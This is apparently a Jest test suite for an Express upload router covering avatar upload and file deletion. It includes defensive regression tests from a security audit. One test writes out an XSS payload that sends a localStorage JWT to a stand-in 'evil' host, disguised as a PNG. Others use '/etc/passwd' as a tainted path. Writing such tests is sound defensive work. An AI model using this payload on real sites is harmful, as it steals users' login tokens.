/**
 * routes/upload.js 上传模块测试（P1 切片）
 *
 * 范式照抄 writing.route.test.js：jest.mock('../config/database') mock 数据库池 +
 * supertest buildApp（authMiddleware 以同款 jest.mock 注入）。
 *
 * authMiddleware mock 特意保留真实 authenticateToken 的"无令牌 401"分支：
 * 路由在端点内部逐个挂 authenticateToken（挂载层不再包），mock 按 Authorization 头
 * 判定——无 Bearer 头 → 401 {error:'未提供认证令牌'}，有头 → 注入 req.userId=7 放行。
 *
 * multer 为真身（diskStorage 真落盘 server/uploads/avatars，成功用例在 afterEach 清理）；
 * rateLimiter 为内存版真身（uploadLimiter 20 次/分，本文件 POST /avatar 用例数在限内）；
 * errorHandler 用真身（DB 失败用例映射 500 {error:'服务器内部错误'}）。
 */

jest.mock('../config/database', function () {
  return { execute: jest.fn(), query: jest.fn(), getConnection: jest.fn() };
});

jest.mock('../middleware/authMiddleware', function () {
  return {
    authenticateToken: function (req, res, next) {
      var header = req.headers['authorization'];
      if (!header || header.indexOf('Bearer ') !== 0) {
        return res.status(401).json({ error: '未提供认证令牌' });
      }
      req.userId = 7;
      next();
    }
  };
});

var pool = require('../config/database');
var fs = require('fs');
var path = require('path');
var express = require('express');
var request = require('supertest');
var uploadRouter = require('../routes/upload');
var errorHandler = require('../middleware/errorHandler');

var AVATARS_DIR = path.join(__dirname, '..', 'uploads', 'avatars');
var SUCCESS_TEST_FILES = []; // 成功用例真实落盘的文件，afterEach 清理

function buildApp() {
  var app = express();
  app.use(express.json());
  app.use('/api/upload', uploadRouter);
  app.use(errorHandler);
  return app;
}

function postAvatar(agentFields) {
  var req = request(buildApp()).post('/api/upload/avatar');
  if (agentFields && agentFields.noAuth !== true) {
    req.set('Authorization', 'Bearer test-token');
  }
  if (agentFields && agentFields.attach) {
    req.attach(agentFields.attach.field, agentFields.attach.buffer, {
      filename: agentFields.attach.filename,
      contentType: agentFields.attach.contentType
    });
  }
  return req;
}

var SMALL_PNG = Buffer.from([
  0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d
]);

describe('routes/upload（POST /avatar P1 契约，数据库池全 mock）', function () {
  beforeEach(function () {
    pool.execute.mockReset();
    pool.query.mockReset();
    pool.getConnection.mockReset();
  });

  afterEach(function () {
    jest.restoreAllMocks();
    SUCCESS_TEST_FILES.forEach(function (filename) {
      try { fs.unlinkSync(path.join(AVATARS_DIR, filename)); } catch (e) { /* 已清理 */ }
    });
    SUCCESS_TEST_FILES = [];
  });

  it('用例1 未登录（无 Authorization 头）→ 401 未提供认证令牌，数据库零调用', async function () {
    var res = await request(buildApp())
      .post('/api/upload/avatar')
      .attach('avatar', SMALL_PNG, { filename: 'a.png', contentType: 'image/png' });

    expect(res.status).toBe(401);
    expect(res.body).toEqual({ error: '未提供认证令牌' });
    expect(pool.execute).not.toHaveBeenCalled();
  });

  it('用例2 已登录但无文件 → 400 请选择要上传的头像文件，数据库零调用', async function () {
    var res = await request(buildApp())
      .post('/api/upload/avatar')
      .set('Authorization', 'Bearer test-token');

    expect(res.status).toBe(400);
    expect(res.body).toEqual({ error: '请选择要上传的头像文件' });
    expect(pool.execute).not.toHaveBeenCalled();
  });

  it('用例3 非图片类型（text/plain）→ 400 中文错误，数据库零调用', async function () {
    var res = await postAvatar({
      attach: { field: 'avatar', buffer: Buffer.from('not an image'), filename: 'note.txt', contentType: 'text/plain' }
    });

    expect(res.status).toBe(400);
    expect(res.body).toEqual({ error: '仅支持 JPG、PNG、WebP、GIF 图片格式' });
    expect(pool.execute).not.toHaveBeenCalled();
  });

  it('用例4 超过 5MB → 400 头像文件大小不能超过 5MB，数据库零调用', async function () {
    var oversized = Buffer.alloc(5 * 1024 * 1024 + 1, 0x41);
    var res = await postAvatar({
      attach: { field: 'avatar', buffer: oversized, filename: 'big.png', contentType: 'image/png' }
    });

    expect(res.status).toBe(400);
    expect(res.body).toEqual({ error: '头像文件大小不能超过 5MB' });
    expect(pool.execute).not.toHaveBeenCalled();
  });

  it('用例5 字段名错误（非 avatar）→ 400 上传字段名必须为 avatar，数据库零调用', async function () {
    var res = await postAvatar({
      attach: { field: 'file', buffer: SMALL_PNG, filename: 'a.png', contentType: 'image/png' }
    });

    expect(res.status).toBe(400);
    expect(res.body).toEqual({ error: '上传字段名必须为 avatar' });
    expect(pool.execute).not.toHaveBeenCalled();
  });

  it('用例6 成功 → 200 且响应恰为 {success:true, url:"/uploads/avatars/<文件名>"}，文件真实落盘', async function () {
    pool.execute.mockResolvedValue([[{ avatar_url: null }], []]);

    var res = await postAvatar({
      attach: { field: 'avatar', buffer: SMALL_PNG, filename: 'photo.png', contentType: 'image/png' }
    });

    expect(res.status).toBe(200);
    expect(res.body.success).toBe(true);
    expect(res.body.url).toMatch(/^\/uploads\/avatars\/.+\.png$/);

    var storedName = res.body.url.split('/').pop();
    SUCCESS_TEST_FILES.push(storedName);
    expect(fs.existsSync(path.join(AVATARS_DIR, storedName))).toBe(true); // <img src> 可直接取到文件
  });

  it('用例7 url 路径格式：用户 id 前缀 + 随机后缀防碰撞，原始文件名不泄露', async function () {
    pool.execute.mockResolvedValue([[{ avatar_url: null }], []]);

    var res = await postAvatar({
      attach: { field: 'avatar', buffer: SMALL_PNG, filename: 'my-secret-photo.png', contentType: 'image/png' }
    });

    expect(res.status).toBe(200);
    // 形态：/uploads/avatars/<userId>-<时间戳>-<随机数>.png
    expect(res.body.url).toMatch(/^\/uploads\/avatars\/7-\d+-\d+\.png$/);
    expect(res.body.url).not.toContain('my-secret-photo'); // 原始文件名不进 url
    SUCCESS_TEST_FILES.push(res.body.url.split('/').pop());
  });

  it('用例8 数据库三连写：SELECT 旧 avatar_url → UPDATE users.avatar_url → INSERT file_uploads(avatar)', async function () {
    pool.execute.mockResolvedValue([[{ avatar_url: null }], []]);

    var res = await postAvatar({
      attach: { field: 'avatar', buffer: SMALL_PNG, filename: 'photo.png', contentType: 'image/png' }
    });

    expect(res.status).toBe(200);
    expect(pool.execute).toHaveBeenCalledTimes(3);
    expect(pool.execute.mock.calls[0][0]).toContain('SELECT avatar_url FROM users WHERE id = ?');

    var updateSql = pool.execute.mock.calls[1][0];
    expect(updateSql).toContain('UPDATE users SET avatar_url = ?');
    expect(pool.execute.mock.calls[1][1][0]).toBe(res.body.url); // url 与响应一致

    var insertSql = pool.execute.mock.calls[2][0];
    expect(insertSql).toContain('INSERT INTO file_uploads');
    expect(insertSql).toContain('"avatar"');
    expect(pool.execute.mock.calls[2][1]).toEqual([
      7, 'photo.png', res.body.url.split('/').pop(), res.body.url,
      expect.any(Number), 'image/png'
    ]);
    SUCCESS_TEST_FILES.push(res.body.url.split('/').pop());
  });

  it('用例9 旧头像替换：SELECT 返回旧 /uploads/ url → unlinkSync 以旧文件绝对路径被调用', async function () {
    var oldUrl = '/uploads/avatars/7-legacy-old.png';
    pool.execute.mockResolvedValue([[{ avatar_url: oldUrl }], []]);
    var unlinkSpy = jest.spyOn(fs, 'unlinkSync'); // 真身执行；旧文件不存在由路由 try/catch 吞掉

    var res = await postAvatar({
      attach: { field: 'avatar', buffer: SMALL_PNG, filename: 'photo.png', contentType: 'image/png' }
    });

    expect(res.status).toBe(200);
    expect(unlinkSpy).toHaveBeenCalledWith(path.join(__dirname, '..', oldUrl));
    SUCCESS_TEST_FILES.push(res.body.url.split('/').pop());
  });

  it('用例10 数据库失败 → 500 服务器内部错误，且刚落盘文件被清理（不残留孤儿文件）', async function () {
    pool.execute.mockRejectedValueOnce(new Error('db down'));
    var unlinkSpy = jest.spyOn(fs, 'unlinkSync');

    var res = await postAvatar({
      attach: { field: 'avatar', buffer: SMALL_PNG, filename: 'photo.png', contentType: 'image/png' }
    });

    expect(res.status).toBe(500);
    expect(res.body).toEqual({ error: '服务器内部错误' });

    expect(unlinkSpy).toHaveBeenCalledTimes(1);
    var cleanedPath = unlinkSpy.mock.calls[0][0];
    expect(cleanedPath.startsWith(AVATARS_DIR)).toBe(true);
    expect(cleanedPath.endsWith('.png')).toBe(true);
    expect(fs.existsSync(cleanedPath)).toBe(false); // 真身 unlink 已执行
  });

  it('用例11 审计🔴-1 PoC 防回归：伪造 Content-Type 的 HTML（声明 image/png）→ 400，无 .html 落盘，数据库零调用', async function () {
    var htmlPayload = Buffer.from('<script>fetch("//evil?"+localStorage.englishLearnJWT)</script>');

    var res = await postAvatar({
      attach: { field: 'avatar', buffer: htmlPayload, filename: 'evil.html', contentType: 'image/png' }
    });

    expect(res.status).toBe(400);
    expect(res.body.error).toBe('文件内容不是有效的图片');
    expect(pool.execute).toHaveBeenCalledTimes(0); // 魔数实证在写库之前
    // 被拒文件已被清理，avatars 目录不存在任何 .html
    var leftovers = fs.existsSync(AVATARS_DIR)
      ? fs.readdirSync(AVATARS_DIR).filter(function (f) { return f.endsWith('.html') || f.endsWith('.svg'); })
      : [];
    expect(leftovers).toEqual([]);
  });

  it('用例12 审计🔴-1 防回归：扩展名由服务端映射生成——真 PNG 但文件名 photo.html → 落盘仍为 .png', async function () {
    pool.execute.mockResolvedValue([[{ avatar_url: null }], []]);

    var res = await postAvatar({
      attach: { field: 'avatar', buffer: SMALL_PNG, filename: 'photo.html', contentType: 'image/png' }
    });

    expect(res.status).toBe(200);
    expect(res.body.url).toMatch(/^\/uploads\/avatars\/7-\d+-\d+\.png$/); // 扩展名来自 mime 映射，不来自客户端文件名
    expect(res.body.url).not.toContain('.html');
    SUCCESS_TEST_FILES.push(res.body.url.split('/').pop());
  });
});

describe('DELETE /api/upload/:id 物理删除前缀断言（审计 🟡-13 防回归）', function () {
  beforeEach(function () {
    pool.execute.mockReset();
    pool.query.mockReset();
    pool.getConnection.mockReset();
  });

  afterEach(function () {
    jest.restoreAllMocks();
  });

  function fileRow(filePath) {
    return [[{ id: 5, file_path: filePath, file_type: 'audio', stored_name: 'a.mp3' }], []];
  }

  it('用例13 file_path 为 /etc/passwd（DB 污染）→ 不做物理删除，只走软删，200', async function () {
    pool.execute
      .mockResolvedValueOnce(fileRow('/etc/passwd'))   // SELECT file_uploads
      .mockResolvedValueOnce([{}, {}]);                // UPDATE 软删
    var unlinkSpy = jest.spyOn(fs, 'unlinkSync').mockImplementation(function () { /* 不真删 */ });

    var res = await request(buildApp())
      .delete('/api/upload/5')
      .set('Authorization', 'Bearer test-token');

    expect(res.status).toBe(200);
    expect(res.body).toEqual({ message: '文件已删除', fileId: 5 });
    expect(unlinkSpy).not.toHaveBeenCalled(); // 前缀不匹配 → 物理删除整体跳过
    var softDelete = pool.execute.mock.calls[1];
    expect(softDelete[0]).toContain('SET is_deleted = 1');
    expect(softDelete[1]).toEqual([5]);
  });

  it('用例14 file_path 相对穿越形态（etc/passwd 无前导斜杠）同样跳过物理删除', async function () {
    pool.execute
      .mockResolvedValueOnce(fileRow('etc/passwd'))
      .mockResolvedValueOnce([{}, {}]);
    var unlinkSpy = jest.spyOn(fs, 'unlinkSync').mockImplementation(function () {});

    var res = await request(buildApp())
      .delete('/api/upload/5')
      .set('Authorization', 'Bearer test-token');

    expect(res.status).toBe(200);
    expect(unlinkSpy).not.toHaveBeenCalled();
  });

  it('用例15 合法 /uploads/audio/ 前缀 → 物理删除以 join 后的绝对路径执行', async function () {
    pool.execute
      .mockResolvedValueOnce(fileRow('/uploads/audio/7-123-456.mp3'))
      .mockResolvedValueOnce([{}, {}]);
    var unlinkSpy = jest.spyOn(fs, 'unlinkSync').mockImplementation(function () {});

    var res = await request(buildApp())
      .delete('/api/upload/5')
      .set('Authorization', 'Bearer test-token');

    expect(res.status).toBe(200);
    expect(unlinkSpy).toHaveBeenCalledTimes(1);
    expect(unlinkSpy).toHaveBeenCalledWith(path.join(__dirname, '..', '/uploads/audio/7-123-456.mp3'));
  });

  it('用例16 文件不存在或不属于当前用户 → 404，零删除', async function () {
    pool.execute.mockResolvedValueOnce([[], []]);

    var res = await request(buildApp())
      .delete('/api/upload/999')
      .set('Authorization', 'Bearer test-token');

    expect(res.status).toBe(404);
    expect(pool.execute).toHaveBeenCalledTimes(1);
  });
});
